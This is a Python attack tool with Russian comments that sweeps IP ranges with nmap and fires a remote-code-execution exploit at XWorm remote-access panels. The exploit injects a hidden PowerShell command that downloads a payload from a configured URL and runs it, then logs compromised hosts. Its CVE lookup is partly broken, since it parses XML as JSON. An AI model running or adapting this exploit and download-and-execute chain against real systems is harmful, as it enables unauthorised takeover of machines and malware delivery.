import socket
import io
import time
import random
import string
import hashlib
import os
from Cryptodome.Cipher import AES
from Cryptodome.Util.Padding import pad, unpad
from colorama import Fore, init
import platform
import argparse
import ipaddress
import threading
from concurrent.futures import ThreadPoolExecutor
import json
import requests
import logging
import nmap
import matplotlib.pyplot as plt
import networkx as nx
from fake_useragent import UserAgent
import xml.etree.ElementTree as ET
from bs4 import BeautifulSoup

# Инициализация
init()
logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
start_time = time.time()

# ======================= КОНФИГУРАЦИЯ =======================
class Config:
    def __init__(self):
        self.config_file = 'config.json'
        self.ips_file = 'ips.txt'
        self.cve_db = 'cve-db.json'
        self.default_config = {
            "max_threads": 50,
            "timeout": 5,
            "key": "<Xwormmm>",
            "ports": "80,443,3389,8000-9000",
            "file_url": "http://example.com/payload.exe",
            "shodan_api_key": "",
            "virustotal_api_key": ""
        }
        self.load_config()

    def load_config(self):
        if not os.path.exists(self.config_file):
            self.save_config()
        
        with open(self.config_file, 'r') as f:
            self.config = json.load(f)
        
        self.config['ports'] = self.parse_ports(self.config.get('ports', '80,443,3389'))
        
        if not os.path.exists(self.ips_file):
            with open(self.ips_file, 'w') as f:
                f.write("192.168.1.0/24\n10.0.0.1-10.0.0.100")

        if not os.path.exists(self.cve_db):
            self.update_cve_database()

    def save_config(self):
        with open(self.config_file, 'w') as f:
            json.dump(self.default_config, f, indent=4)

    def parse_ports(self, ports_config):
        ports = []
        for part in ports_config.split(','):
            part = part.strip()
            if '-' in part:
                start, end = map(int, part.split('-'))
                ports.extend(range(start, end + 1))
            else:
                ports.append(int(part))
        return ports

    def get_ips(self):
        ips = []
        with open(self.ips_file, 'r') as f:
            for line in f:
                line = line.strip()
                if not line:
                    continue
                if '-' in line:
                    start_ip, end_ip = line.split('-')
                    start = ipaddress.IPv4Address(start_ip)
                    end = ipaddress.IPv4Address(end_ip)
                    while start <= end:
                        ips.append(str(start))
                        start += 1
                else:
                    try:
                        network = ipaddress.ip_network(line, strict=False)
                        ips.extend([str(host) for host in network.hosts()])
                    except:
                        ips.append(line)
        return list(set(ips))

    def update_cve_database(self):
        try:
            url = "https://cve.mitre.org/data/downloads/allitems.xml"
            response = requests.get(url)
            with open(self.cve_db, 'wb') as f:
                f.write(response.content)
            logging.info("CVE database updated successfully")
        except Exception as e:
            logging.error(f"Failed to update CVE database: {e}")

config = Config()

# ======================= РАСШИРЕННОЕ СКАНИРОВАНИЕ =======================
class AdvancedScanner:
    def __init__(self):
        self.nm = nmap.PortScanner()
        self.ua = UserAgent()

    def ping_scan(self, hosts):
        """Быстрое обнаружение активных хостов"""
        self.nm.scan(hosts=hosts, arguments='-sn')
        return [host for host in self.nm.all_hosts() if self.nm[host].state() == 'up']

    def os_detection(self, host):
        """Определение операционной системы"""
        self.nm.scan(hosts=host, arguments='-O')
        if 'osmatch' in self.nm[host]:
            return self.nm[host]['osmatch'][0]['name']
        return "Unknown"

    def service_detection(self, host, port):
        """Определение сервиса на порту"""
        self.nm.scan(hosts=host, ports=str(port), arguments='-sV')
        try:
            return self.nm[host]['tcp'][port]['name']
        except:
            return "Unknown"

    def cve_check(self, service, version):
        """Проверка на известные уязвимости"""
        try:
            with open(config.cve_db, 'r') as f:
                cve_data = json.load(f)
                for cve in cve_data:
                    if service.lower() in cve['description'].lower() and version in cve['description']:
                        return cve['id']
        except:
            pass
        return None

    def get_random_user_agent(self):
        """Случайный User-Agent"""
        return self.ua.random

# ======================= ВИЗУАЛИЗАЦИЯ =======================
class NetworkVisualizer:
    def __init__(self):
        self.graph = nx.Graph()

    def add_node(self, ip, info):
        """Добавление узла сети"""
        self.graph.add_node(ip, **info)

    def add_connection(self, ip1, ip2, info):
        """Добавление соединения между узлами"""
        self.graph.add_edge(ip1, ip2, **info)

    def visualize(self, filename="network_map.png"):
        """Визуализация сети"""
        plt.figure(figsize=(12, 8))
        pos = nx.spring_layout(self.graph)
        nx.draw(self.graph, pos, with_labels=True, node_size=2000, font_size=10)
        plt.savefig(filename)
        plt.close()
        logging.info(f"Network map saved to {filename}")

# ======================= ЭКСПЛОИТ =======================
class XwormExploit:
    @staticmethod
    def genid(length=8):
        return ''.join(random.choice(string.ascii_uppercase + string.digits) for _ in range(length))

    @staticmethod
    def sendpacket(sock, packet, key):
        key_hash = hashlib.md5(key.encode('utf-8')).digest()
        crypto = AES.new(key_hash, AES.MODE_ECB)
        data = packet.get_bytes()
        encrypted = crypto.encrypt(pad(data, 16))
        sock.send(str(len(encrypted)).encode('utf-8') + b'\0')
        sock.send(encrypted)
        return encrypted

    @staticmethod
    def rce(host, port, key, file_url):
        """Улучшенная версия вашего эксплойта"""
        client_id = XwormExploit.genid()
        
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(15)  # Увеличен таймаут
            sock.connect((host, port))
            
            # Первый пакет - рукопожатие
            handshake_packet = Packet(b'hrdp', client_id.encode('utf-8'))
            XwormExploit.sendpacket(sock, handshake_packet, key)
            time.sleep(0.5)
            
            # Определение типа файла
            file_extension = '.bat' if file_url.lower().endswith('.bat') else '.exe'
            random_filename = f"{XwormExploit.genid(5)}{file_extension}"
            
            # Команда для выполнения
            ps_command = (
                f"start powershell.exe -WindowStyle Hidden "
                f"$url = \\\"{file_url}\\\"; "
                f"taskkill /f /IM mstsc.exe; "
                f"$outputPath = \\\"$env:TEMP\\\\{random_filename}\\\"; "
                f"[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12; "
                f"Invoke-WebRequest -Uri $url -OutFile $outputPath -UserAgent '{UserAgent().random}'; "
                f"Start-Sleep -s 3; "
            )
            
            if file_extension == '.bat':
                ps_command += f"Start-Process -FilePath 'cmd.exe' -ArgumentList '/c', $outputPath; "
            else:
                ps_command += f"Start-Process -FilePath $outputPath; "
            
            ps_command += "taskkill /f /IM mstsc.exe"
            
            # Пакет с эксплойтом
            exploit_packet = Packet(
                b'hrdp+', 
                client_id.encode('utf-8'), 
                b" lol", 
                f"\" & {ps_command}".encode('utf-8'),
                b"1:1"
            )
            
            XwormExploit.sendpacket(sock, exploit_packet, key)
            sock.close()
            return True
        except Exception as e:
            logging.error(f"Exploit failed on {host}:{port} - {str(e)}")
            return False

# ======================= ОСНОВНОЙ СКАНЕР =======================
class XwormScanner:
    def __init__(self):
        self.scanner = AdvancedScanner()
        self.visualizer = NetworkVisualizer()
        self.vulnerable_hosts = []
        self.scanned_hosts = 0
        self.lock = threading.Lock()

    def scan_target(self, host, port):
        try:
            # Проверка порта
            if not self.check_port(host, port):
                return

            logging.info(f"Scanning {host}:{port}")
            
            # Сбор информации
            os_info = self.scanner.os_detection(host)
            service = self.scanner.service_detection(host, port)
            cve = self.scanner.cve_check(service, "1.0")  # Упрощенная проверка CVE
            
            # Попытка эксплуатации
            exploit_success = XwormExploit.rce(
                host, port, 
                config.config['key'], 
                config.config['file_url']
            )
            
            # Сохранение результатов
            with self.lock:
                host_info = {
                    'ip': host,
                    'port': port,
                    'os': os_info,
                    'service': service,
                    'cve': cve,
                    'exploited': exploit_success
                }
                
                if exploit_success:
                    self.vulnerable_hosts.append(host_info)
                    logging.warning(f"VULNERABLE: {host}:{port} - {service}")
                
                # Добавление в визуализатор
                self.visualizer.add_node(host, {'os': os_info})
                if cve:
                    self.visualizer.add_node(cve, {'type': 'cve'})
                    self.visualizer.add_connection(host, cve, {'type': 'vulnerability'})
                
                self.scanned_hosts += 1
                
        except Exception as e:
            logging.error(f"Error scanning {host}:{port}: {str(e)}")

    def check_port(self, host, port):
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.settimeout(config.config['timeout'])
                return s.connect_ex((host, port)) == 0
        except:
            return False

    def scan_network(self):
        ips = config.get_ips()
        ports = config.config['ports']
        max_threads = config.config['max_threads']
        
        # Быстрое ping-сканирование
        logging.info("Starting ping scan...")
        active_hosts = self.scanner.ping_scan(','.join(ips))
        logging.info(f"Found {len(active_hosts)} active hosts")
        
        # Полное сканирование
        logging.info("Starting full scan...")
        with ThreadPoolExecutor(max_workers=max_threads) as executor:
            for host in active_hosts:
                for port in ports:
                    executor.submit(self.scan_target, host, port)
        
        # Сохранение результатов
        self.save_results()
        self.visualizer.visualize()
        
        # Отчет
        report = (
            f"\n[SCAN SUMMARY]\n"
            f"Scanned hosts: {len(active_hosts)}\n"
            f"Scanned ports: {len(ports)}\n"
            f"Vulnerable hosts: {len(self.vulnerable_hosts)}\n"
            f"Time elapsed: {time.time() - start_time:.2f} seconds\n"
        )
        
        logging.info(report)
        return report

    def save_results(self):
        # Сохранение в JSON
        with open('scan_results.json', 'w') as f:
            json.dump({
                'vulnerable_hosts': self.vulnerable_hosts,
                'scan_time': time.time() - start_time
            }, f, indent=4)
        
        # Сохранение в текстовый файл
        with open('vulnerable_hosts.txt', 'w') as f:
            for host in self.vulnerable_hosts:
                f.write(f"{host['ip']}:{host['port']} - {host['service']}")
                if host['cve']:
                    f.write(f" (CVE: {host['cve']})")
                f.write("\n")

# ======================= ГЛАВНАЯ ФУНКЦИЯ =======================
def main():
    # Очистка экрана
    os.system("cls") if platform.system() == "Windows" else os.system("clear")
    
    # Красивый баннер
    print(Fore.RED + r"""
   _____ __    _ __                                   ____  ____________
  / ___// /_  (_) /__      ______  _________ ___     / __ \/ ____/ ____/
  \__ \/ __ \/ / __/ | /| / / __ \/ ___/ __ `__ \   / /_/ / /   / __/   
 ___/ / / / / / /_ | |/ |/ / /_/ / /  / / / / / /  / _, _/ /___/ /___   
/____/_/ /_/_/\__/ |__/|__/\____/_/  /_/ /_/ /_/  /_/ |_|\____/_____/   
                                                                        
""" + Fore.RESET)
    print(" " * 30 + "Advanced Network Scanner\n")
    
    # Запуск сканирования
    scanner = XwormScanner()
    report = scanner.scan_network()
    
    print(Fore.CYAN + report + Fore.RESET)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(Fore.RED + "\n[!] Scan interrupted by user" + Fore.RESET)
    except Exception as e:
        print(Fore.RED + f"\n[!] Critical error: {str(e)}" + Fore.RESET)